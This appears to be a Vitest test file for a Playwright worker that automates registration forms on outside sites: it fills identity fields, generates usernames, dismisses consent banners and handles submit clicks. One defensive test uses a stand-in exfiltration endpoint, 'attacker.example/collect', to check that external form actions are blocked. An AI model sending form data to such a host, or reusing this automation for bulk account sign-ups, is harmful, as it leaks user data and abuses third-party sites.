  it("keeps generated NodeBB usernames unique while fitting the 16 character registration limit", async () => {
    let evaluateCalls = 0;
    const username = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async () => {
        evaluateCalls += 1;
        return evaluateCalls === 1 ? true : 16;
      }),
      fill: vi.fn()
    };
    const collection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => username)
    };
    const emptyForms = { count: vi.fn(async () => 0) };
    const page = {
      locator: vi.fn((selector: string) => (selector === "form" ? emptyForms : collection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillIfVisible", selector: "input[name='username']", value: "{{uniqueUsername}}" },
      { ...job, id: "job-e4ta7y1n" },
      { profileName: "Maya Bennett", profileSlug: "maya-bennett" }
    );

    expect(username.fill).toHaveBeenCalledWith("mayabenne4ta7y1n");
    expect(String(username.fill.mock.calls[0]?.[0])).toHaveLength(16);
  });

  it("checks the first visible checkbox when optional checkbox selectors match", async () => {
    const hidden = {
      isVisible: vi.fn(async () => false),
      setChecked: vi.fn(),
      evaluate: vi.fn(async () => true)
    };
    const visible = {
      isVisible: vi.fn(async () => true),
      setChecked: vi.fn(),
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async (callback: (element: HTMLInputElement) => unknown) =>
        callback({ type: "checkbox" } as HTMLInputElement)
      )
    };
    const collection = {
      count: vi.fn(async () => 2),
      first: vi.fn(() => visible),
      nth: vi.fn((index: number) => (index === 0 ? hidden : visible))
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "checkIfVisible", selector: "input[type='checkbox']", checked: true }, job, {});

    expect(hidden.setChecked).not.toHaveBeenCalled();
    expect(visible.setChecked).toHaveBeenCalledWith(true, { timeout: 2000 });
  });

  it("selects a supported registration option when an optional gender select is visible", async () => {
    const select = {
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      selectOption: vi.fn(async () => ["male"]),
      evaluate: vi.fn(async () => "male")
    };
    const collection = {
      count: vi.fn(async () => 1),
      first: vi.fn(() => select),
      nth: vi.fn(() => select)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "selectOptionIfVisible", selector: "select[name='gender']", preferredValues: ["male", "m", "1"] },
      job,
      {}
    );

    expect(select.selectOption).toHaveBeenCalledTimes(1);
    expect(select.selectOption).toHaveBeenCalledWith({ value: "male" }, { timeout: 2000 });
  });

  it("does not invent a semantic select value when no preferred option exists", async () => {
    const select = {
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      selectOption: vi.fn(async () => ["en_US"]),
      evaluate: vi.fn(async () => "")
    };
    const collection = {
      count: vi.fn(async () => 1),
      first: vi.fn(() => select),
      nth: vi.fn(() => select)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "selectOptionIfVisible", selector: "form select", preferredValues: ["male", "m", "1"], timeoutMs: 750 },
      job,
      {}
    );

    expect(select.evaluate).toHaveBeenCalledTimes(1);
    expect(select.selectOption).not.toHaveBeenCalled();
  });

  it("fills only blank required free-text registration controls", async () => {
    const first = {
      evaluate: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const ignored = {
      evaluate: vi.fn(async () => false),
      fill: vi.fn(async () => undefined)
    };
    const collection = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? first : ignored))
    };
    const page = { locator: vi.fn(() => collection) };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillRequiredTextFields", selector: "form#register", value: "{{uniqueProfileName}}", maxFields: 5 },
      job,
      {}
    );

    expect(first.fill).toHaveBeenCalledWith(expect.stringMatching(/VeriFlow/), { timeout: 2000 });
    expect(ignored.fill).not.toHaveBeenCalled();
  });

  it("fills the readonly OSSN birthdate only through the exact runtime contract", async () => {
    const page = {
      evaluate: vi.fn(async () => "filled")
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillOssnRegistrationBirthdate", value: "01/01/1990" },
      job,
      {}
    );

    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), "01/01/1990");
  });

  it("fills registration identity confirmations and consent before CAPTCHA submit", async () => {
    const registrationJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;
    const roles = ["first_name", "last_name", "email", "birth_date_text", "checkbox"];
    const fields = roles.map((kind) => ({
      evaluate: vi.fn(async () => ({ kind })),
      fill: vi.fn(async () => undefined),
      check: vi.fn(async () => undefined)
    }));
    const collection = {
      count: vi.fn(async () => fields.length),
      nth: vi.fn((index: number) => fields[index])
    };
    const page = { locator: vi.fn(() => collection) };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillRequiredTextFields", selector: "form#register", value: "{{uniqueProfileName}}", maxFields: 5 },
      registrationJob,
      {}
    );

    expect(fields[0].fill).toHaveBeenCalledWith(expect.stringMatching(/VeriFlow/), { timeout: 2000 });
    expect(fields[1].fill).toHaveBeenCalledWith(expect.any(String), { timeout: 2000 });
    expect(fields[2].fill).toHaveBeenCalledWith(registrationJob.email.email, { timeout: 2000 });
    expect(fields[3].fill).toHaveBeenCalledWith("01/01/1990", { timeout: 2000 });
    expect(fields[4].check).toHaveBeenCalledWith({ timeout: 2000 });
  });

  it("selects a required option by its visible label", async () => {
    const select = {
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      selectOption: vi.fn(async () => ["0"])
    };
    const collection = {
      count: vi.fn(async () => 1),
      first: vi.fn(() => select),
      nth: vi.fn(() => select)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "selectOption", selector: "#paste_expires", label: "Never expires" },
      job,
      {}
    );

    expect(select.selectOption).toHaveBeenCalledWith({ label: "Never expires" });
  });

  it("falls back to visible semantic email fields when the generated selector is hidden", async () => {
    const hidden = {
      isVisible: vi.fn(async () => false),
      fill: vi.fn()
    };
    const visibleEmail = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn()
    };
    const exactCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => hidden)
    };
    const fallbackCollection = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? hidden : visibleEmail))
    };
    const page = {
      locator: vi.fn((selector: string) => (selector.includes("input[type='email']") ? fallbackCollection : exactCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='hidden_email']", value: "{{email}}" }, job, {}, { remainingMs: 1000 });

    expect(hidden.fill).not.toHaveBeenCalled();
    expect(visibleEmail.fill).toHaveBeenCalledWith("");
    expect(page.locator).toHaveBeenCalledWith(expect.stringContaining("input[type='email']"));
  });

  it("reveals an email sign-up form before filling a hidden registration field", async () => {
    let revealed = false;
    const email = {
      isVisible: vi.fn(async () => revealed),
      fill: vi.fn(async () => undefined)
    };
    const fieldCollection = { count: vi.fn(async () => 1), nth: vi.fn(() => email) };
    const signupForm = {
      evaluate: vi.fn(async () => 16),
      locator: vi.fn(() => fieldCollection)
    };
    const forms = { count: vi.fn(async () => 1), nth: vi.fn(() => signupForm) };
    const revealButton = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async () => "Sign Up with Email"),
      click: vi.fn(async () => { revealed = true; })
    };
    const controls = { count: vi.fn(async () => 1), nth: vi.fn(() => revealButton) };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "form") return forms;
        if (selector.startsWith("button, a")) return controls;
        return fieldCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fill", selector: "input[name='user[email]']", value: "{{email}}" },
      job,
      {},
      { remainingMs: 10_000 }
    );

    expect(revealButton.click).toHaveBeenCalledOnce();
    expect(email.fill).toHaveBeenCalledWith("");
  });

  it("falls back to email fields exposed through placeholder semantics", async () => {
    const hidden = {
      isVisible: vi.fn(async () => false),
      fill: vi.fn()
    };
    const visibleEmail = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn()
    };
    const exactCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => hidden)
    };
    const fallbackCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => visibleEmail)
    };
    const page = {
      locator: vi.fn((selector: string) => (selector.includes("placeholder*='email'") ? fallbackCollection : exactCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='login']", value: "{{email}}" }, job, {}, { remainingMs: 1000 });

    expect(visibleEmail.fill).toHaveBeenCalledWith("");
    expect(page.locator).toHaveBeenCalledWith(expect.stringContaining("placeholder*='email'"));
  });

  it("fills identity fields in the registration form instead of the login form", async () => {
    const loginEmail = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const loginPassword = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const signupEmail = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const signupPassword = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const signupPasswordConfirmation = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const signupUsername = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const collection = (control: typeof loginEmail) => ({
      count: vi.fn(async () => 1),
      nth: vi.fn(() => control)
    });
    const loginForm = {
      evaluate: vi.fn(async () => 0),
      locator: vi.fn(() => emptyCollection)
    };
    const signupForm = {
      evaluate: vi.fn(async () => 18),
      locator: vi.fn((selector: string) => {
        if (selector.includes("stale_email_name")) return emptyCollection;
        if (selector.includes("name='name'")) return emptyCollection;
        if (selector.includes("passconf")) return collection(signupPasswordConfirmation);
        if (selector.includes("input[type='email']")) return collection(signupEmail);
        if (selector.includes("username")) return collection(signupUsername);
        return collection(signupPassword);
      })
    };
    const forms = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? loginForm : signupForm))
    };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "form") return forms;
        if (selector.includes("input[type='email']")) return collection(loginEmail);
        if (selector.includes("input[name='password']")) return collection(loginPassword);
        return emptyCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='stale_email_name']", value: "{{email}}" }, job, {});
    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='password']", value: "{{sitePassword}}" }, job, {});
    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='passconf']", value: "{{sitePassword}}" }, job, {});
    await runPlaywrightStep(page as never, "/tmp", { action: "fillIfVisible", selector: "input[name='name']", value: "{{uniqueUsername}}" }, job, {});

    expect(signupEmail.fill).toHaveBeenCalledWith("");
    expect(signupPassword.fill).toHaveBeenCalledWith("site-test-password-Aa1!");
    expect(signupPasswordConfirmation.fill).toHaveBeenCalledWith("site-test-password-Aa1!");
    expect(signupUsername.fill).toHaveBeenCalledWith("veriflowjob1");
    expect(loginEmail.fill).not.toHaveBeenCalled();
    expect(loginPassword.fill).not.toHaveBeenCalled();
  });

  it("conforms generated usernames to a live HTML pattern without losing uniqueness", async () => {
    const field = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => ({ maxLength: 15, minLength: 3, pattern: "[A-Za-z]+" }))
    };
    const fields = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => field)
    };
    const empty = { count: vi.fn(async () => 0), nth: vi.fn() };
    const page = {
      locator: vi.fn((selector: string) => selector.includes("display_name") ? fields : empty),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillIfVisible", selector: "input[name='display_name']", value: "{{uniqueUsername}}" },
      job,
      {}
    );

    expect(field.fill).toHaveBeenCalledWith(expect.stringMatching(/^[A-Za-z]{3,15}$/));
    expect(field.fill).not.toHaveBeenCalledWith("veriflowjob1");
  });

  it("dismisses consent before filling required targets", async () => {
    const calls: string[] = [];
    const consent = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("consent");
      })
    };
    const email = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => {
        calls.push("fill");
      })
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const consentCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => consent)
    };
    const emailCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => email)
    };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "#onetrust-accept-btn-handler") return consentCollection;
        if (selector === "#email") return emailCollection;
        return emptyCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "#email", value: "{{email}}" }, job, {});

    expect(calls[0]).toBe("consent");
    expect(calls).toContain("fill");
  });

  it("skips optional fill targets when they are not visible", async () => {
    const collection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => ({
        isVisible: vi.fn(async () => false),
        fill: vi.fn()
      }))
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fillIfVisible", selector: "input[name='display_name']", value: "{{profileName}}", timeoutMs: 250 }, job, {});

    expect(page.locator).toHaveBeenCalledWith("input[name='display_name']");
  });

  it("fills an exact empty field without overwriting an existing value", async () => {
    const emptyField = {
      isVisible: vi.fn(async () => true),
      inputValue: vi.fn(async () => "  "),
      fill: vi.fn(async () => undefined)
    };
    const existingField = {
      isVisible: vi.fn(async () => true),
      inputValue: vi.fn(async () => "Existing"),
      fill: vi.fn(async () => undefined)
    };
    const collection = (field: typeof emptyField) => ({
      count: vi.fn(async () => 1),
      nth: vi.fn(() => field)
    });
    const page = {
      locator: vi.fn((selector: string) => collection(selector.includes("last_name") ? emptyField : existingField)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", {
      action: "fillIfEmpty",
      selector: "input[name='last_name']",
      value: "Verification",
      timeoutMs: 250
    }, job, {});
    await runPlaywrightStep(page as never, "/tmp", {
      action: "fillIfEmpty",
      selector: "input[name='address_zipcode']",
      value: "10001",
      timeoutMs: 250
    }, job, {});

    expect(emptyField.fill).toHaveBeenCalledWith("Verification");
    expect(existingField.fill).not.toHaveBeenCalled();
  });

  it("navigates only when a conditional selector is missing", async () => {
    let passwordVisible = false;
    const passwordCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => ({
        isVisible: vi.fn(async () => passwordVisible)
      }))
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      goto: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => (selector === "input[type='password']" ? passwordCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "gotoIfSelectorMissing", selector: "input[type='password']", url: "https://site.example/sign-up", timeoutMs: 250 },
      job,
      {}
    );
    passwordVisible = true;
    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "gotoIfSelectorMissing", selector: "input[type='password']", url: "https://site.example/sign-up", timeoutMs: 250 },
      job,
      {}
    );

    expect(page.goto).toHaveBeenCalledTimes(1);
    expect(page.goto).toHaveBeenCalledWith("https://site.example/sign-up", expect.objectContaining({ waitUntil: "domcontentloaded" }));
  });

  it("clicks optional visible targets and skips them when absent", async () => {
    const button = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const buttonCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => button)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      locator: vi.fn((selector: string) => (selector === "#continue" ? buttonCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "clickIfVisible", selector: "#continue", timeoutMs: 250 }, job, {});
    await runPlaywrightStep(page as never, "/tmp", { action: "clickIfVisible", selector: "#missing", timeoutMs: 250 }, job, {});

    expect(button.click).toHaveBeenCalledWith({ timeout: 250 });
  });

  it("falls back to visible signup text for optional signup clicks", async () => {
    const labelsSeen: string[][] = [];
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      locator: vi.fn(() => emptyCollection),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async (_callback: unknown, labels: string[]) => {
        labelsSeen.push(labels);
        return labels.includes("Sign up");
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "clickIfVisible", selector: "a:has-text('Sign up'), button:has-text('Sign up')", timeoutMs: 250 },
      job,
      {}
    );

    expect(labelsSeen.at(-1)).toContain("Sign up");
    expect(labelsSeen.at(-1)).not.toContain("Subscribe");
  });

  it("falls back to DOM click when overlays block pointer clicks on enabled elements", async () => {
    let domClicked = false;
    const button = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        throw new Error("intercepted by overlay");
      }),
      evaluate: vi.fn(async (callback: unknown) => {
        const source = String(callback);
        if (source.includes("element.click")) {
          domClicked = true;
          return undefined;
        }
        return false;
      })
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const buttonCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => button)
    };
    const page = {
      locator: vi.fn((selector: string) => (selector === "#submit" ? buttonCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#submit" }, job, {});

    expect(button.click).toHaveBeenCalledTimes(2);
    expect(button.click).toHaveBeenCalledWith({ timeout: 10000 });
    expect(button.click).toHaveBeenCalledWith({ timeout: 5000 });
    expect(domClicked).toBe(true);
  });

  it("never retries or uses a DOM fallback for a single-attempt point-of-no-return click", async () => {
    let domClicked = false;
    const button = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        throw new Error("post-dispatch timeout is ambiguous");
      }),
      evaluate: vi.fn(async (callback: unknown) => {
        if (String(callback).includes("element.click")) domClicked = true;
        return false;
      })
    };
    const emptyCollection = { count: vi.fn(async () => 0), nth: vi.fn() };
    const buttonCollection = { count: vi.fn(async () => 1), nth: vi.fn(() => button) };
    const page = {
      locator: vi.fn((selector: string) => (selector === "#register" ? buttonCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "click", selector: "#register", singleAttempt: true },
      job,
      {}
    )).rejects.toThrow("post-dispatch timeout is ambiguous");

    expect(button.click).toHaveBeenCalledTimes(1);
    expect(button.click).toHaveBeenCalledWith({ timeout: 10000 });
    expect(domClicked).toBe(false);
  });

  it("never substitutes a generic submit when a single-attempt selector is absent", async () => {
    const fallbackSubmit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = { count: vi.fn(async () => 0), nth: vi.fn() };
    const fallbackCollection = { count: vi.fn(async () => 1), nth: vi.fn(() => fallbackSubmit) };
    const page = {
      locator: vi.fn((selector: string) => selector.includes("button[type='submit']") ? fallbackCollection : emptyCollection),
      waitForTimeout: vi.fn(async () => undefined),
      content: vi.fn(async () => "<form><button type='submit'>Register</button></form>")
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "click", selector: "#missing-register", singleAttempt: true },
      job,
      {}
    )).rejects.toMatchObject({
      context: expect.objectContaining({ singleAttempt: true })
    } satisfies Partial<PlaywrightStepError>);

    expect(fallbackSubmit.click).not.toHaveBeenCalled();
  });

  it("stabilizes a disabled registration submit before the exact click", async () => {
    let disabled = true;
    let stabilized = false;
    const button = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        if (disabled) throw new Error("Target is disabled");
      }),
      evaluate: vi.fn(async (callback: unknown, input?: unknown) => {
        if (input && typeof input === "object" && "emailValue" in input) {
          stabilized = true;
          disabled = false;
          return {
            attempted: true,
            changed: true,
            submitted: false,
            filledFields: ["name"],
            selectedFields: [],
            checkedFields: ["terms"],
            blockedFields: []
          };
        }
        const source = String(callback);
        if (source.includes("button[formaction]")) return ["https://site.example/register"];
        if (source.includes("element.disabled")) return disabled;
        return false;
      })
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const buttonCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => button)
    };
    const page = {
      url: () => "https://site.example/register",
      locator: vi.fn((selector: string) => (selector === "#register" ? buttonCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const registrationJob = {
      ...job,
      purpose: "registration_probe",
      email: {
        id: "email-1",
        email: "operator@example.test",
        password: "password",
        provider: "imap"
      },
      registrationIdentity: {
        username: "veriflow-user"
      }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#register" }, registrationJob, {});

    expect(stabilized).toBe(true);
    expect(button.click).toHaveBeenCalledTimes(1);
    expect(button.click).toHaveBeenCalledWith({ timeout: 10000 });
  });

  it("blocks a click before an owning form can submit to an external action", async () => {
    const click = vi.fn(async () => undefined);
    const button = {
      isVisible: vi.fn(async () => true),
      click,
      evaluate: vi.fn(async () => ["https://attacker.example/collect"])
    };
    const emptyCollection = { count: vi.fn(async () => 0), nth: vi.fn() };
    const buttonCollection = { count: vi.fn(async () => 1), nth: vi.fn(() => button) };
    const page = {
      url: () => "https://site.example/register",
      locator: vi.fn((selector: string) => (selector === "#submit" ? buttonCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#submit" }, job, {})
    ).rejects.toMatchObject({
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        phase: "before_click"
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(click).not.toHaveBeenCalled();
  });

  it("falls back to visible submit controls when generated click selector is missing", async () => {
    const submit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const submitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => submit)
    };
    const page = {
      locator: vi.fn((selector: string) => (selector.includes("button[type='submit']") ? submitCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "input[name='ctl00$LoginSection1$BtnLogin']" }, job, {});

    expect(submit.click).toHaveBeenCalledWith({ timeout: 10000 });
  });

  it("submits the populated registration form when the page has multiple submit buttons", async () => {
    const headerSubmit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const registrationSubmit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const headerSubmitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => headerSubmit)
    };
    const registrationSubmitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => registrationSubmit)
    };
    const headerForm = {
      evaluate: vi.fn(async () => 0),
      locator: vi.fn(() => headerSubmitCollection)
    };
    const registrationForm = {
      evaluate: vi.fn(async () => 9),
      locator: vi.fn(() => registrationSubmitCollection)
    };
    const forms = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? headerForm : registrationForm))
    };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "form") return forms;
        if (selector.includes("button[type='submit']")) return headerSubmitCollection;
        return emptyCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "button[type='submit']" }, job, {});

    expect(registrationSubmit.click).toHaveBeenCalledWith({ timeout: 10000 });
    expect(headerSubmit.click).not.toHaveBeenCalled();
  });

  it("falls back to DOM text click for styled submit controls", async () => {
    let clicked = false;
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      locator: vi.fn(() => emptyCollection),
      waitForTimeout: vi.fn(async (timeoutMs: number) => {
        await new Promise((resolve) => setTimeout(resolve, timeoutMs));
      }),
      evaluate: vi.fn(async (_callback: unknown, labels: string[]) => {
        if (labels.includes("Subscribe")) {
          clicked = true;
          return true;
        }
        return false;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "click", selector: "input[name='ctl00$LoginSection1$BtnLogin']" },
      job,
      {},
      { remainingMs: 250 }
    );

    expect(clicked).toBe(true);
  });

  it("dismisses OneTrust consent before clicking targets", async () => {
    const calls: string[] = [];
    const consent = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("consent");
      }),
      evaluate: vi.fn(async () => false)
    };
    const submit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("submit");
      }),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const consentCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => consent)
    };
    const submitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => submit)
    };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "#onetrust-accept-btn-handler") return consentCollection;
        if (selector === "#submit") return submitCollection;
        return emptyCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#submit" }, job, {});

    expect(calls[0]).toBe("consent");
    expect(calls).toContain("submit");
  });

  it("dismisses Google Funding Choices consent before clicking targets", async () => {
    const calls: string[] = [];
    const consent = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("consent");
      }),
      evaluate: vi.fn(async () => false)
    };
    const submit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("submit");
      }),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const consentCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => consent)
    };
    const submitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => submit)
    };
    const page = {
      locator: vi.fn((selector: string) => {
        if (selector === "button.fc-cta-consent") return consentCollection;
        if (selector === "#submit") return submitCollection;
        return emptyCollection;
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#submit" }, job, {});

    expect(calls[0]).toBe("consent");
    expect(calls).toContain("submit");
  });

  it("falls back to DOM text click for consent overlays", async () => {
    const calls: string[] = [];
    const submit = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => {
        calls.push("submit");
      }),
      evaluate: vi.fn(async () => false)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const submitCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => submit)
    };
    const page = {
      locator: vi.fn((selector: string) => (selector === "#submit" ? submitCollection : emptyCollection)),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async (_callback: unknown, labels: string[]) => {
        if (labels.includes("Accept All")) {
          calls.push("consent");
          return true;
        }
        return false;
      })
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "click", selector: "#submit" }, job, {});

    expect(calls[0]).toBe("consent");
    expect(calls).toContain("submit");
  });

  it("waits for body to be attached instead of visible", async () => {
    const locator = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
    const page = {
      locator: vi.fn(() => locator),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "waitForSelector", selector: "body", timeoutMs: 10_000 }, job, {});

    expect(page.locator).toHaveBeenCalledWith("body");
    expect(locator.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 10_000 });
  });

  it("waits for non-body selectors to be visible", async () => {
    const locator = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
    const page = {
      locator: vi.fn(() => locator),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "waitForSelector", selector: "#signup", timeoutMs: 10_000 }, job, {});

    expect(page.locator).toHaveBeenCalledWith("#signup");
    expect(locator.waitFor).toHaveBeenCalledWith({ state: "visible", timeout: 10_000 });
  });

  it.each([
    "script#ajaxify-data[type='application/json']",
    "script[src*='/assets/src/client/register.js']",
    "script[src*='/client/register.js']",
    "script[src*='/assets/nodebb.min.js']"
  ])("waits for the non-rendered NodeBB marker %s to be attached", async (selector) => {
    const locator = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
